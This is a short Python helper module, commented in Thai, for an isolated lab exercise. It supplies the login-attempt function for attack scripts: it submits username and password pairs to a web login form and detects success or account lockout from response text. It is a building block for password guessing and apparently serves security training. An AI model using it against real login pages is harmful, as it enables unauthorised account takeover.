"""ฟังก์ชันร่วมสำหรับสคริปต์โจมตีใน Lab Grp2 (ใช้เฉพาะเครือข่าย Lab ที่แยกไว้เท่านั้น)"""
import requests

SUCCESS_MARK = "เข้าสู่ระบบสำเร็จ"
LOCKED_MARK = "ถูกล็อก"


def try_login(session: requests.Session, url: str, username: str, password: str) -> str:
    """ส่งฟอร์ม Login 1 ครั้ง คืนค่า SUCCESS / FAILED / LOCKED / ERROR"""
    try:
        resp = session.post(
            url,
            data={"Username": username, "Password": password},
            timeout=10,
            allow_redirects=True,
        )
    except requests.RequestException as exc:
        return f"ERROR: {exc}"
    if SUCCESS_MARK in resp.text or resp.url.rstrip("/").endswith("/Success"):
        return "SUCCESS"
    if LOCKED_MARK in resp.text:
        return "LOCKED"
    return "FAILED"


def new_session() -> requests.Session:
    s = requests.Session()
    # เชื่อมตรงเข้าเซิร์ฟเวอร์ Lab เสมอ ไม่ผ่าน Proxy ของเครื่องผู้โจมตี
    s.trust_env = False
    s.headers.update({"User-Agent": "Grp2-Lab-Attack-Script/1.0"})
    return s
